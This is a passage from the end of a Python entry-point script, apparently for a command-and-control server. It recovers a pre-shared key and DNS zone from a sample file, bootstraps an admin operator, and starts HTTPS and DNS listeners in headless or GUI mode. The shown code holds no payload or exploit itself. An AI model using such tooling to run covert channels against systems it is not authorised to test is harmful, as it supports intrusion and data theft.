        psk, zone = recover_material(Path(args.sample).read_bytes())
        print(f"psk  {psk.hex()}\nzone {zone}")
        return 0

    store = Store()
    if args.bootstrap and store.ops_empty():
        name, _, pw = args.bootstrap.partition(":")
        store.add_op(name, pw, "admin", [])

    core = Core(store, queue.Queue(),
                {"host": args.host, "https_port": args.https_port,
                 "dns_port": args.dns_port, "zone": args.zone,
                 "turbo": args.turbo})
    if args.headless:
        if store.ops_empty():
            print("no operators: pass --bootstrap user:pass")
            return 1
        try:
            headless(core, store)
        except KeyboardInterrupt:
            core.stop()
        return 0
    App(store, core)
    return 0


if __name__ == "__main__":
    sys.exit(main())